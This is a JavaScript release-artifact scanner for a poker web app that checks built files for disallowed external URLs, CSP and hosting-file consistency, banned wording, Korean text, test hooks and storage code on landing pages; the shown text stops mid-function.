// scan-dist.mjs — release-artifact guardrail scan (I-24; ADR-0012 scope S1-S7 + S8 from the W5 R0 lead review M1 + S9
// from lead review 2 R0-L12 + S10 from 2-3 + the final rules S11-S13 of story 5-3 + S14 from W6 G-01; SS2/SS3/SS28/SS31/US45, D31 P11).
//
//   node frontend/scripts/scan-dist.mjs              scan frontend/dist + the en/ja dictionaries + the legal copy;
//                                                    exit 1 on any hit
//   node frontend/scripts/scan-dist.mjs --ko         same, for a VITE_FEATURE_KO=true build (S4 off — local only, D31)
//   node frontend/scripts/scan-dist.mjs --e2e        same, for a VITE_E2E=true build: S7 turns into the other half of the
//                                                    pair (Q-004) — each E2E marker must be PRESENT at least once, so a
//                                                    0 in the release scan means "stripped", not "never there"
//   node frontend/scripts/scan-dist.mjs --self-test  plant violations in a temp dir; exit 0 only if every planted case
//                                                    is caught by its rule and a clean sample passes
//
// Relaxations come from explicit arguments only, never from the environment: a CI step that scans the release build
// must not turn S4/S7 off because VITE_* happens to be set in its shell (review m7).
//
// Inputs: text files under dist (.html .js .css .json .xml .txt .svg .webmanifest; data: URIs blanked first, binaries
// skipped), the i18n dictionaries src/app/i18n/{en,ja}.ts and the legal copy src/app/landing/legal-copy.ts, imported
// directly (Node strips their erasable types — that is why those files have no imports).
// Rules (lists and reasoned allow-lists live in scan-allow.json):
//   S1 dormant/scripted markers and old route literals      dist (markers include the session fake client: a
//                                                           release build never contains createFakeClient)
//   S2 third-party hotlinks                                 dist
//   S3 external URLs: http(s) and ws(s), any letter case,  dist (JSON-style escaped slashes `https:\/\/` are
//      same origin as an allow entry (and inside its       unescaped first)
//      path, if it has one); protocol-relative `//host` in
//      attributes, url(), JSX props and JS strings (fetch,
//      import, sendBeacon, src) is never allowed
//   S4 Hangul syllables outside the one allowed sentence     dist (D31 P4/P11: scan-allow hangul_allowed, the G-01
//      (ko.ts, a /ko/ page, any other Korean = a hit),      ko notice; legacy/ is caught by S1's markers)
//      unless --ko
//   S5 currency symbol (half- or full-width) next to a       i18n + legal copy values + HTML text (bundle JS excluded:
//      number, 円/ドル after one (lead R4-L11)              regex `$1`)
//   S6 banned words and their inflected forms (contextual:  i18n + legal copy values + HTML text
//      disclosure keys only — in HTML, the en/ja values of
//      those keys)
//   S7 E2E hook names: 0 in a release build; with --e2e     dist
//      each pair marker >= 1 (Q-004)
//   S8 no Worker / WebSocket / RTCPeerConnection in the     dist: the module scripts of each HTML file and their
//      code that runs before the gate (SS2 rule 3)          static imports (dynamic import() chunks are excluded)
//   S9 offline practice flow: every dynamic import() and    dist: everything reachable from app.html, static and
//      Worker script reachable from the app is either       dynamic edges followed; names come from the Vite
//      preloaded by the shell warm-up or declared       output `[name]-[hash8].js`. A preload entry that no
//      outside the practice flow (scan-allow practice_flow) longer matches a reachable chunk is a finding too, and
//                                                           so is a computed import() without a listed signature
//   S10 hosting files: dist/_headers with a `/*` CSP that   dist (copied from public/; 2-3 story task 1.3; _routes.json
//      has connect-src, dist/_redirects, and dist/_routes.json  from U-R1-7; the local-model pair from lead R2-L9)
//      = Functions on /api/* only; the local model flag as
//      built and connect-src's loopback sources agree
//   S11 static pages (5-3 AC-1/3/4/15/18/19): each page and dist/*.html, dist/sitemap.xml (ADR-0013, routes.v1
//      404.html generated (no stub marker, no `{{`), its     static_pages, D31 P10)
//      <html lang>, no inline script, robots meta only on
//      app.html / 404.html, no ko hreflang or /ko/ link
//      anywhere, sitemap = the two landing URLs
//   S12 data: fonts (`url(data:font…` and the like)          dist .css/.html (M53-02: CSP font-src 'self' would
//                                                           silently drop them; tokens.md 3.2)
//   S13 landing chunks: every chunk the landing pages load  dist: static and dynamic edges from index.html and
//      (now or lazily) has no storage, key or P2P code      ja/index.html (SS31 rules 4-6, story AC-6)
//   S14 THIRD-PARTY-LICENSES.txt (G-01): there, with a      dist (written by scripts/third-party-licenses.mjs; the
//      JS, a CSS, a font and a pre-bundled package and      completeness check is that build step — this one catches
//      the license texts that go with them, and the         a file that is missing or cut short)
//      sound credit CC BY requires
// S3's allow list has three sources: scan-allow.json external_urls (namespaces, error-message links, the origin, the
// source link), the connect-src sources of dist/_headers (relays, BYOK providers, analytics, and local loopback with
// any port when the local model is built on) and the key screens' external links — "Get a key" and "Ollama docs" — read from
// src/app/settings/external-links.ts (3-3 AC-2, D-33-9), the same file the app renders them from, so the built links
// and the allow-list cannot drift apart. The second is read from the built file, so the hosts the app may contact are
// listed in ONE place — _headers, which app/__tests__/csp.contract.test.ts ties to session relayOrigins() and ai
// PROVIDER_HOSTS; the third are navigations (new tab), never fetches.
import { mkdtempSync, mkdirSync, readdirSync, readFileSync, rmSync, statSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { fileURLToPath, pathToFileURL } from 'node:url';

const HERE = path.dirname(fileURLToPath(import.meta.url));
const FRONTEND = path.resolve(HERE, '..');
const LEGAL_COPY = path.join(FRONTEND, 'src', 'app', 'landing', 'legal-copy.ts');
const TEXT_EXT = new Set(['.html', '.js', '.css', '.json', '.xml', '.txt', '.svg', '.webmanifest']);
const HANGUL = /[\uAC00-\uD7A3]/g;

export function loadRules(file = path.join(HERE, 'scan-allow.json')) {
  return JSON.parse(readFileSync(file, 'utf8'));
}

const escapeRe = (s) => s.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
const latin = (w) => /^[\x20-\x7e]+$/.test(w);
// Inflection suffixes a banned Latin word may carry on its right (lead R4-L11).
const SUFFIX = '(?:s|es|ed|ing|er|ers)';
/**
 * A banned word's pattern. Latin: from a word start, case-insensitively, the word itself or with one SUFFIX ("Daily
 * quests", "leaderboards", "buying"), and on an e-final word also its stem without the e ("Purchased", "purchasing"),
 * then a word end. The left edge and the closed suffix list keep request, question(s), storage and restore out.
 * Japanese words match as substrings.
 * ponytail: suffixes only — doubled consonants, -ly and hyphenated forms are not derived (shopping, optimally and top-up
 * are listed by hand); when a review or a regression shows another, add that form to banned_everywhere (no new rule).
 */
export function wordRe(word) {
  if (!latin(word)) return new RegExp(escapeRe(word), 'g');
  const forms = [`${escapeRe(word)}${SUFFIX}?`];
  if (/[a-z]e$/i.test(word)) forms.push(`${escapeRe(word.slice(0, -1))}${SUFFIX}`);
  return new RegExp(`(?<![A-Za-z0-9])(?:${forms.join('|')})(?![A-Za-z0-9])`, 'gi');
}

// Pages config files without an extension (read for S3's allow list and S10, not scanned as content).
const HOSTING_FILES = new Set(['_headers', '_redirects']);

function walk(dir, out = []) {
  for (const name of readdirSync(dir)) {
    const p = path.join(dir, name);
    if (statSync(p).isDirectory()) walk(p, out);
    else if (TEXT_EXT.has(path.extname(name).toLowerCase()) || HOSTING_FILES.has(name)) out.push(p);
  }
  return out;
}

/** Visible text of an HTML document: scripts, styles and tags removed, entities for quotes decoded. */
export function htmlText(html) {
  return html
    .replace(/<!--[\s\S]*?-->/g, ' ')
    .replace(/<(script|style)[\s\S]*?<\/\1>/gi, ' ')
    .replace(/<[^>]+>/g, ' ')
    .replace(/&#39;|&apos;/g, "'")
    .replace(/&quot;/g, '"')
    .replace(/&amp;/g, '&')
    .replace(/\s+/g, ' ');
}

/**
 * S3: an absolute URL is allowed when its origin equals an allow entry's origin and, if the entry has a path, the URL
 * stays inside that path (segment boundary). Exact origins stop look-alikes such as checkypoker.pages.dev.evil.example
 * or localhost.evil.example, which a plain string prefix let through. Unparseable URLs are not allowed.
 */
export function allowedUrl(raw, allowList) {
  let url;
  try {
    url = new URL(raw);
  } catch {
    return false;
  }
  return allowList.some(({ prefix }) => {
    // A CSP source with a wildcard port (`http://localhost:*`): same scheme and host, any port, any path.
    const anyPort = /^([a-z][a-z0-9+.-]*):\/\/(.+):\*$/i.exec(prefix);
    if (anyPort) return url.protocol === `${anyPort[1].toLowerCase()}:` && url.hostname === anyPort[2].toLowerCase();
    const allow = new URL(prefix);
    if (url.origin !== allow.origin) return false;
    const base = allow.pathname;
    return base === '/' || url.pathname === base || url.pathname.startsWith(base.endsWith('/') ? base : `${base}/`);
  });
}

// Absolute URLs S3 checks against the allow list: web and socket schemes in any letter case (a relay or TURN URL
// is wss://; `new URL()` lower-cases scheme and host before the origin comparison).
const ABSOLUTE_URL = /\b(?:https?|wss?):\/\/[^\s"'`)<>\\]+/gi;

// Protocol-relative references (`//host/x`) in HTML attributes, compiled JSX props, CSS url() and JS strings: the page
// origin never needs them (own files are root-relative), so any is an external reference S3 must not wave through. A
// JS string counts when it starts with `//` and a dotted host (fetch("//h.x/t"), import("//h.x/m.js"),
// sendBeacon('//h.x/b')) — a bare "//" (URL parsing code) or "//#" is not a host.
const PROTOCOL_RELATIVE = [
  /\b(?:src|href|action|formaction|poster|data|srcset)\s*=\s*["']?\s*\/\/(?=[^\s/"'>])/gi,
  /\b(?:src|href|action|formAction|poster|srcSet)\s*:\s*["'`]\/\/(?=[^\s/"'`])/g,
  /url\(\s*["']?\/\/(?=[^\s/"')])/gi,
  /["'`]\/\/(?=(?:[a-z0-9-]+\.)+[a-z0-9-]+(?::\d+)?(?:[/?#"'`]))/gi,
];

const PRE_GATE_APIS = [/\bnew\s+Worker\b/g, /\bWebSocket\b/g, /\bRTCPeerConnection\b/g];

/** Dist-relative paths of the chunks that run before the gate: module scripts and modulepreloads of every HTML file. */
function htmlEntryChunks(html) {
  const out = [];
  for (const m of html.matchAll(/<script\b[^>]*\btype=["']module["'][^>]*\bsrc=["']\/([^"']+\.js)["']/gi)) out.push(m[1]);
  for (const m of html.matchAll(/<script\b[^>]*\bsrc=["']\/([^"']+\.js)["'][^>]*\btype=["']module["']/gi)) out.push(m[1]);
  for (const m of html.matchAll(/<link\b[^>]*\brel=["']modulepreload["'][^>]*\bhref=["']\/([^"']+\.js)["']/gi)) out.push(m[1]);
  return out;
}

/** Static `import ... from "./x.js"` / `import "./x.js"` / `export ... from` targets; `import("./x.js")` is not one. */
function staticImports(js) {
  return [...js.matchAll(/\b(?:import|export)\s*(?:[\w$*{}\s,]+?\s*from\s*)?["'](\.{1,2}\/[^"']+?\.js)["']/g)].map((m) => m[1]);
}

/** S8 over `files` (dist-relative path -> text): everything reachable from an HTML entry through static imports. */
export function scanPreGate(files) {
  const out = [];
  const seen = new Set();
  const queue = [];
  for (const [name, text] of files) if (name.endsWith('.html')) queue.push(...htmlEntryChunks(text));
  while (queue.length > 0) {
    const name = path.posix.normalize(queue.shift());
    if (seen.has(name) || !files.has(name)) continue;
    seen.add(name);
    const js = files.get(name);
    for (const re of PRE_GATE_APIS) findAll(re, js, 'S8', name, out);
    for (const dep of staticImports(js)) queue.push(path.posix.join(path.posix.dirname(name), dep));
  }
  return out;
}

/** Vite chunk name of a dist file: `assets/metrics.worker-DMX0OOAG.js` -> `metrics.worker` (default 8-char hash). */
export function chunkName(file) {
  return path.posix.basename(file).replace(/-[\w-]{8}\.js$/, '');
}

/**
 * The lazy loads of one chunk: `import("./x.js")` and `new Worker(new URL("x.js", import.meta.url))` targets as
 * dist-relative paths, plus the offset of any import() whose specifier is computed (it cannot be checked, so it is a
 * finding of its own).
 */
function lazyLoads(name, js) {
  const dir = path.posix.dirname(name);
  const resolve = (spec) => (spec.startsWith('/') ? spec.slice(1) : path.posix.normalize(path.posix.join(dir, spec)));
  const loads = [];
  for (const m of js.matchAll(/\bimport\(\s*["'`]([^"'`]+?\.js)["'`]\s*\)/g)) loads.push({ target: resolve(m[1]), at: m.index });
  for (const m of js.matchAll(/\bnew\s+(?:Shared)?Worker\(\s*(?:""\s*\+\s*)?new\s+URL\(\s*["'`]([^"'`]+?\.js)["'`]/g)) loads.push({ target: resolve(m[1]), at: m.index });
  const computed = [...js.matchAll(/\bimport\(\s*(?!["'`])/g)].map((m) => m.index);
  return { loads, computed };
}

/**
 * S9 (lead review 2 R0-L12, review 3 R0-L29): once the shell warm-up has run after the gate, the practice flow —
 * Practice -> "Deal me in" -> Leave, again and again — must fetch nothing, so every lazily loaded chunk the app can
 * reach must be one the warm-up loads (`flow.preloaded`), a static import of one of those (it loads with its importer,
 * so a later import() of it fetches nothing — S-01's import() of KeysSection, which the practice chunk imports
 * statically: R2 review m-7), or one declared as never part of that flow (`flow.outside`, with a reason). Static
 * imports of an `outside` chunk do not count: that chunk is not loaded in the practice flow. Static imports load with
 * their importer and are only followed. An import() with a computed specifier is a finding unless a listed library
 * signature (`flow.computed_imports`) follows it — today only react-router's framework-mode loader.
 * ponytail: chunks are matched by name from Vite's default `[name]-[hash].js` pattern and the two lazy-load shapes
 * Rollup emits today; re-check on a Vite/Rollup major upgrade or a custom chunkFileNames (the self-test's synthetic
 * samples would not notice a format change).
 */
export function scanPracticeFlow(files, flow) {
  const out = [];
  const entry = files.get(flow.entry);
  if (entry === undefined) return [hit('S9', flow.entry, 0, `practice flow entry ${flow.entry} is missing`)];
  const known = new Set([...flow.preloaded, ...flow.outside].map((e) => e.chunk));
  const preloaded = new Set(flow.preloaded.map((e) => e.chunk));
  const warm = [...files.keys()].filter((name) => preloaded.has(chunkName(name)));
  while (warm.length > 0) {
    const name = warm.shift();
    for (const dep of staticImports(files.get(name) ?? '')) {
      const target = path.posix.join(path.posix.dirname(name), dep);
      if (!known.has(chunkName(target))) warm.push(target);
      known.add(chunkName(target));
    }
  }
  const reached = new Set();
  const seen = new Set();
  const queue = htmlEntryChunks(entry);
  while (queue.length > 0) {
    const name = path.posix.normalize(queue.shift());
    if (seen.has(name) || !files.has(name)) continue;
    seen.add(name);
    const js = files.get(name);
    for (const dep of staticImports(js)) queue.push(path.posix.join(path.posix.dirname(name), dep));
    const { loads, computed } = lazyLoads(name, js);
    // A computed specifier cannot be checked; one is accepted only next to a listed library signature (300 chars).
    for (const at of computed) if (!flow.computed_imports.some((c) => js.slice(at, at + 300).includes(c.near))) out.push(hit('S9', name, at, js));
    for (const { target, at } of loads) {
      reached.add(chunkName(target));
      if (!known.has(chunkName(target))) out.push(hit('S9', name, at, js));
      queue.push(target);
    }
  }
  for (const { chunk } of flow.preloaded) {
    if (!reached.has(chunk)) out.push(hit('S9', flow.entry, 0, `preload entry "${chunk}" matches no chunk reachable from ${flow.entry}`));
  }
  return out;
}

function hit(rule, where, offset, text) {
  const start = Math.max(0, offset - 30);
  return { rule, where, offset, snippet: text.slice(start, offset + 50).replace(/\s+/g, ' ') };
}

function findAll(re, text, rule, where, out) {
  re.lastIndex = 0;
  for (const m of text.matchAll(re.global ? re : new RegExp(re.source, `${re.flags}g`))) out.push(hit(rule, where, m.index, text));
}

/** The `/*` block's Content-Security-Policy of a Pages `_headers` file, or null. */
function siteCsp(headersText) {
  let inSite = false;
  for (const line of headersText.split('\n')) {
    if (line.trim() === '' || line.trimStart().startsWith('#')) continue;
    if (!/^\s/.test(line)) {
      inSite = line.trim() === '/*';
      continue;
    }
    const m = /^\s+Content-Security-Policy:\s*(.+)$/i.exec(line);
    if (inSite && m) return m[1];
  }
  return null;
}

/** S3 allow entries from the connect-src of dist/_headers: every URL-like source ('self' and keywords skipped). */
export function connectSrcAllowList(headersText) {
  const csp = siteCsp(headersText) ?? '';
  const directive = csp.split(';').map((d) => d.trim().split(/\s+/)).find(([name]) => name === 'connect-src') ?? [];
  return directive.slice(1).filter((t) => /^[a-z][a-z0-9+.-]*:\/\//i.test(t)).map((prefix) => ({ prefix, why: 'dist/_headers connect-src (CSP, csp.contract.test.ts)' }));
}

// The Functions file whose KR_BLOCK switch decides the Functions routes (5-1's dormant Korea block, lead R4-L6).
const MIDDLEWARE = path.join(FRONTEND, 'functions', '_middleware.ts');

/**
 * The _routes.json a build must ship (routes.v1): functions.routes_json (`/api/*` only) while the Korea block is off —
 * every release so far — and functions.routes_json_kr_on (`/*`) when its KR_BLOCK is on, because the block has to see
 * every request (lead R4-L6 ②: the turned-on value is decided here, so turning the block on changes no line of this
 * file). The same values as csp.contract.test.ts and functions/_middleware.test.ts.
 */
export function routesJsonFor(krBlock) {
  return { version: 1, include: [krBlock ? '/*' : '/api/*'], exclude: [] };
}

/**
 * KR_BLOCK as shipped in frontend/functions/_middleware.ts, imported with Node's type stripping like the dictionaries.
 * ponytail: works while that file has no imports (Node needs explicit .ts specifiers, wrangler does not); if it gains
 * one, move KR_BLOCK into an import-free file both read.
 */
export async function loadKrBlock(file = MIDDLEWARE) {
  const { KR_BLOCK } = await import(pathToFileURL(file).href);
  if (typeof KR_BLOCK !== 'boolean') throw new Error(`scan-dist: KR_BLOCK in ${file} is not a boolean`);
  return KR_BLOCK;
}

/** Whether `text` is JSON with the same value as `expected`, keys in the same order; malformed text is not. */
function sameJson(text, expected) {
  try {
    return JSON.stringify(JSON.parse(text)) === JSON.stringify(expected);
  } catch {
    return false;
  }
}

/**
 * The local model flag as built: flags.ts' object literal, which the minifier emits in the entry chunk as
 * `FEATURE_LOCAL_LLM:!0` (on) or `!1` (off). null = not found in any chunk (a changed minifier output, or no app).
 */
export function builtLocalModel(files) {
  for (const [name, text] of files) {
    if (!name.endsWith('.js')) continue;
    const m = /FEATURE_LOCAL_LLM:(!0|!1|true|false)\b/.exec(text);
    if (m) return m[1] === '!0' || m[1] === 'true';
  }
  return null;
}

const LOOPBACK_SOURCE = /^https?:\/\/(?:localhost|127\.0\.0\.1|\[::1\])(?::|\/|$)/i;

/**
 * S10: the Pages hosting files are in dist, and _headers has a site-wide CSP with connect-src, each directive once.
 * A repeated directive is ignored by browsers (the first wins, CSP3), while a reader of the file may take the later one
 * — S3's allow list above reads the first, like a browser, so S10 makes the duplicate itself a violation.
 * _routes.json must keep Functions on /api/* only (routes.v1 functions.routes_json): a missing file lets wrangler
 * generate one, and a wider include sends static requests through Functions (ADR-0013, Workers Free daily budget).
 * With 5-1's dormant Korea block on (`krBlock`, its KR_BLOCK) the include is `/*` on purpose (routesJsonFor), and a
 * half-on build — the switch on, the routes still `/api/*`, so only /api/turn would be blocked — is a finding too.
 * The local model (lead R2-L9, SEC-R2-09): its flag as built and connect-src's loopback sources go together. On without
 * loopback is a Local card the browser then blocks; loopback while off opens the page's CSP to every local port for
 * nothing. A flag that cannot be read is a finding too, so a change in the minifier's output fails loudly here.
 */
export function scanHostingFiles(files, krBlock = false) {
  const out = [];
  const headersText = files.get('_headers');
  const csp = headersText === undefined ? null : siteCsp(headersText);
  if (headersText === undefined) out.push(hit('S10', '_headers', 0, 'dist/_headers is missing (frontend/public/_headers)'));
  else if (!/(?:^|;)\s*connect-src\s/.test(csp ?? '')) out.push(hit('S10', '_headers', 0, 'no /* Content-Security-Policy with connect-src'));
  const names = (csp ?? '').split(';').map((d) => d.trim().split(/\s+/)[0].toLowerCase()).filter((n) => n !== '');
  const twice = names.find((n, i) => names.indexOf(n) !== i);
  if (twice !== undefined) out.push(hit('S10', '_headers', 0, `CSP ${twice} twice (browsers use the first)`));
  if (!files.has('_redirects')) out.push(hit('S10', '_redirects', 0, 'dist/_redirects is missing (frontend/public/_redirects)'));
  const routes = files.get('_routes.json');
  if (routes === undefined) out.push(hit('S10', '_routes.json', 0, 'dist/_routes.json is missing (frontend/public/_routes.json)'));
  else if (!sameJson(routes, routesJsonFor(krBlock))) out.push(hit('S10', '_routes.json', 0, `dist/_routes.json is not "${routesJsonFor(krBlock).include[0]} only" (KR_BLOCK ${krBlock})`));
  const local = builtLocalModel(files);
  const loopback = connectSrcAllowList(headersText ?? '').some((e) => LOOPBACK_SOURCE.test(e.prefix));
  if (local === null) out.push(hit('S10', 'flags', 0, 'FEATURE_LOCAL_LLM not found in the built JS (flags.ts literal)'));
  else if (local && !loopback) out.push(hit('S10', '_headers', 0, 'local model built on, but connect-src has no loopback source'));
  else if (!local && loopback) out.push(hit('S10', '_headers', 0, 'connect-src allows loopback, but the local model is built off (R2-L9)'));
  return out;
}


/** `text` with every allowed Korean sentence blanked, so S4 sees only Hangul outside them. */
export function withoutAllowedHangul(text, rules) {
  let rest = text;
  for (const { text: sentence } of rules.hangul_allowed) rest = rest.split(sentence).join(' ');
  return rest;
}

// S12: a font inlined as a data: URI (CSP font-src 'self' blocks it, so the page would silently fall back).
const DATA_FONT = /url\(\s*["']?data:(?:font\/|application\/(?:x-)?font)/gi;

/** Scans one dist text file (S1, S2, S3, S4, S7, S12 and, for HTML, S5/S6 on the visible text). */
export function scanFile(name, raw, rules, opts) {
  const out = [];
  if (/\.(?:css|html)$/.test(name)) findAll(DATA_FONT, raw, 'S12', name, out);
  const text = raw.replace(/data:[^"')\s]+/g, 'data:');
  for (const m of rules.dormant_markers) findAll(new RegExp(escapeRe(m), 'g'), text, 'S1', name, out);
  for (const r of rules.dormant_routes) findAll(new RegExp(`["'\`]${escapeRe(r)}["'\`]`, 'g'), text, 'S1', name, out);
  for (const h of rules.hotlinks) findAll(new RegExp(escapeRe(h), 'gi'), text, 'S2', name, out);
  // `https:\/\/` is how a URL looks inside a JSON string in a bundle; read it as the URL it becomes at runtime.
  const urls = text.replace(/\\\//g, '/');
  // License texts are quoted verbatim and name their authors' sites; the file is plain text, so nothing there is fetched.
  for (const m of name === LICENSE_FILE ? [] : urls.matchAll(ABSOLUTE_URL)) {
    if (!allowedUrl(m[0], rules.external_urls)) out.push(hit('S3', name, m.index, urls));
  }
  for (const re of PROTOCOL_RELATIVE) findAll(re, urls, 'S3', name, out);
  if (!opts.ko) findAll(HANGUL, withoutAllowedHangul(text, rules), 'S4', name, out);
  if (!opts.e2e) for (const n of rules.e2e_names) findAll(new RegExp(escapeRe(n), 'g'), text, 'S7', name, out);
  if (name.endsWith('.html')) out.push(...scanWords(htmlText(text), rules, name, opts.disclosureSentences ?? []));
  return out;
}

/** S5 + S6 on one piece of user-facing text. `allowedSentences` are removed first (contextual disclosure rule). */
export function scanWords(text, rules, where, allowedSentences = []) {
  const out = [];
  findAll(new RegExp(rules.currency, 'g'), text, 'S5', where, out);
  for (const w of rules.banned_everywhere) findAll(wordRe(w), text, 'S6', where, out);
  findAll(new RegExp(rules.banned_store, 'gi'), text, 'S6', where, out);
  findAll(new RegExp(rules.banned_pro, 'g'), text, 'S6', where, out);
  let rest = text;
  for (const s of allowedSentences) rest = rest.split(s).join(' ');
  for (const w of rules.disclosure_only.words) findAll(wordRe(w), rest, 'S6', where, out);
  return out;
}

/** S5 + S6 over a dictionary; disclosure-only words are allowed in the listed G-2 keys only. */
export function scanDictionary(lang, dict, rules) {
  const out = [];
  for (const [key, value] of Object.entries(dict)) {
    const allowed = rules.disclosure_only.keys.includes(key) ? [value] : [];
    out.push(...scanWords(value, rules, `${lang}:${key}`, allowed));
  }
  return out;
}

/** The en/ja values of the G-2 disclosure keys: the only sentences in which disclosure-only words may appear in HTML. */
export function disclosureSentences(dicts, rules) {
  return dicts.flatMap((d) => rules.disclosure_only.keys.map((k) => d[k]).filter((v) => typeof v === 'string'));
}

// ---- S11 static pages ----------------------------------------------------------------------------------------------

// The generated static pages, by dist path — the same list as app/landing/pages.ts STATIC_PAGES + NOT_FOUND_FILE
// (app/__tests__/scan-dist.rules.test.ts compares the two). lang = the document's <html lang>.
export const STATIC_HTML = [
  { file: 'index.html', lang: 'en', robots: false },
  { file: 'ja/index.html', lang: 'ja', robots: false },
  { file: 'legal/terms.html', lang: 'en', robots: false },
  { file: 'legal/privacy.html', lang: 'en', robots: false },
  { file: 'ja/legal/terms.html', lang: 'ja', robots: false },
  { file: 'ja/legal/privacy.html', lang: 'ja', robots: false },
  { file: '404.html', lang: 'en', robots: true },
];
const SITEMAP_URLS = ['https://checkypoker.pages.dev/', 'https://checkypoker.pages.dev/ja/'];
const ROBOTS_META = /<meta\s+name=["']robots["']/i;
const INLINE_SCRIPT = /<script\b(?![^>]*\bsrc=)[^>]*>/gi;

/**
 * S11: the static pages exist and were generated (the stub's marker and `{{` gone), carry their language, no inline
 * script, a robots meta only where it belongs (app.html and 404.html — the landing and legal pages get the pre-launch
 * noindex from _headers alone, D-53-1), and no Korean page, hreflang or link anywhere (D31 P10); sitemap.xml lists the
 * two landing URLs and nothing else. `landingH1` = the en/ja land.h1 values, which the landing pages must show.
 */
export function scanStaticPages(files, landingH1) {
  const out = [];
  for (const { file, lang, robots } of STATIC_HTML) {
    const html = files.get(file);
    if (html === undefined) {
      out.push(hit('S11', file, 0, `${file} is missing`));
      continue;
    }
    if (html.includes('checky:static-page')) out.push(hit('S11', file, html.indexOf('checky:static-page'), html));
    if (html.includes('{{')) out.push(hit('S11', file, html.indexOf('{{'), html));
    if (!new RegExp(`<html\\s+lang="${lang}"`).test(html)) out.push(hit('S11', file, 0, `<html lang="${lang}"> missing`));
    if (ROBOTS_META.test(html) !== robots) out.push(hit('S11', file, 0, robots ? 'robots noindex meta missing' : 'robots meta on an indexable page'));
    if (file.endsWith('index.html') && !htmlText(html).includes(landingH1[lang])) out.push(hit('S11', file, 0, 'land.h1 not on the page'));
  }
  const app = files.get('app.html');
  if (app !== undefined && !ROBOTS_META.test(app)) out.push(hit('S11', 'app.html', 0, 'robots noindex meta missing'));
  for (const [name, text] of files) {
    if (!name.endsWith('.html') && name !== 'sitemap.xml') continue;
    findAll(INLINE_SCRIPT, text, 'S11', name, out);
    findAll(/hreflang=["']ko\b|["']\/ko\/|https:\/\/checkypoker\.pages\.dev\/ko\b/gi, text, 'S11', name, out);
  }
  const sitemap = files.get('sitemap.xml');
  if (sitemap === undefined) out.push(hit('S11', 'sitemap.xml', 0, 'dist/sitemap.xml is missing'));
  else {
    const locs = [...sitemap.matchAll(/<loc>([^<]*)<\/loc>/g)].map((m) => m[1]);
    if (JSON.stringify(locs) !== JSON.stringify(SITEMAP_URLS)) out.push(hit('S11', 'sitemap.xml', 0, `sitemap <loc> = ${locs.join(' ')}`));
  }
  return out;
}

// ---- S13 landing chunks ----------------------------------------------------------------------------------------------

const LANDING_ENTRIES = ['index.html', 'ja/index.html'];
// Storage, the BYOK key store and the P2P runtime: none may be loaded by the landing (SS31 rules 4-6). Names as they
// survive minification (property and global names, the key prefix literal, Trystero's package name in its banner).
const LANDING_BANNED = [/\bindexedDB\b/g, /\bsessionStorage\b/g, /\blocalStorage\b/g, /cp\.byok/g, /trystero/gi, /\bRTCPeerConnection\b/g, /\bWebSocket\b/g];

/** S13 over `files`: every chunk reachable from the landing pages, through static imports and import() alike. */
export function scanLandingChunks(files) {
  const out = [];
  const seen = new Set();
  const queue = LANDING_ENTRIES.flatMap((f) => (files.has(f) ? htmlEntryChunks(files.get(f)) : []));
  while (queue.length > 0) {
    const name = path.posix.normalize(queue.shift());
    if (seen.has(name) || !files.has(name)) continue;
    seen.add(name);
    const js = files.get(name);
    for (const re of LANDING_BANNED) findAll(re, js, 'S13', name, out);
    for (const dep of staticImports(js)) queue.push(path.posix.join(path.posix.dirname(name), dep));
    for (const { target } of lazyLoads(name, js).loads) queue.push(target);
    // Vite's preload map lists a lazy chunk's dependencies as "assets/x.js" strings.
    for (const m of js.matchAll(/["'](assets\/[\w.-]+\.js)["']/g)) queue.push(m[1]);
  }
  return out;
}

export const LICENSE_FILE = 'THIRD-PARTY-LICENSES.txt';
const LICENSE_MARKS = ['react-dom ', 'tailwindcss ', 'pretendard-jp ', ', inside mqtt', 'Permission is hereby granted', 'SIL OPEN FONT LICENSE', 'Apache License', '"Magic Wand Noise" by Mike Koenig'];

/** S14: the license file is in dist and has the marks of each kind of entry. */
export function scanLicenseFile(files) {
  const text = files.get(LICENSE_FILE);
  if (text === undefined) return [hit('S14', LICENSE_FILE, 0, `dist/${LICENSE_FILE} is missing`)];
  return LICENSE_MARKS.filter((m) => !text.includes(m)).map((m) => hit('S14', LICENSE_FILE, 0, `"${m.trim()}" not found`));
}

/** S7 (--e2e): the release scan's 0 means something only if the E2E build has each pair marker (Q-004). */
export function scanE2EPresence(files, rules) {
  const all = [...files.values()].join('\n');
  return rules.e2e_pair.filter((n) => !all.includes(n)).map((n) => hit('S7', 'dist', 0, `E2E marker ${n} not found in an --e2e scan`));
}

/** How often each E2E name appears in `files` (printed by every scan: the two outputs side by side are the pair). */
export function e2eCounts(files, rules) {
  const all = [...files.values()].join('\n');
  return Object.fromEntries(rules.e2e_names.map((n) => [n, all.split(n).length - 1]));
}

/** S3 allow entries for the key screens' external links (src/app/settings/external-links.ts — no imports, erasable TS). */
export async function loadExternalLinks(file = path.join(FRONTEND, 'src', 'app', 'settings', 'external-links.ts')) {
  const mod = await import(pathToFileURL(file).href);
  return mod.EXTERNAL_LINKS.map((prefix) => ({ prefix, why: 'K-01/K-02 external link (app/settings/external-links.ts, D-33-9)' }));
}

export async function scan({ dist, i18nDir, legalCopy = null, rules = loadRules(), ko = false, e2e = false, links = [], krBlock = false, stats = {} }) {
  const findings = [];
  // Dist-relative POSIX paths, so S8 can follow `./x.js` imports the way the browser resolves them.
  const files = new Map(walk(dist).map((file) => [path.relative(dist, file).split(path.sep).join('/'), readFileSync(file, 'utf8')]));
  const dicts = {};
  for (const lang of ['en', 'ja']) dicts[lang] = (await import(pathToFileURL(path.join(i18nDir, `${lang}.ts`)).href))[lang];
  const allowed = disclosureSentences([dicts.en, dicts.ja], rules);
  const withHeaders = { ...rules, external_urls: [...rules.external_urls, ...connectSrcAllowList(files.get('_headers') ?? ''), ...links] };
  for (const [name, text] of files) if (name !== '_headers' && name !== '_redirects') findings.push(...scanFile(name, text, withHeaders, { ko, e2e, disclosureSentences: allowed }));
  findings.push(...scanHostingFiles(files, krBlock));
  findings.push(...scanPreGate(files));
  findings.push(...scanPracticeFlow(files, rules.practice_flow));
  findings.push(...scanStaticPages(files, { en: dicts.en['land.h1'] ?? '', ja: dicts.ja['land.h1'] ?? '' }));
  findings.push(...scanLandingChunks(files));
  findings.push(...scanLicenseFile(files));
  if (e2e) findings.push(...scanE2EPresence(files, rules));
  for (const lang of ['en', 'ja']) findings.push(...scanDictionary(lang, dicts[lang], rules));
  if (legalCopy !== null) {
    const mod = await import(pathToFileURL(legalCopy).href);
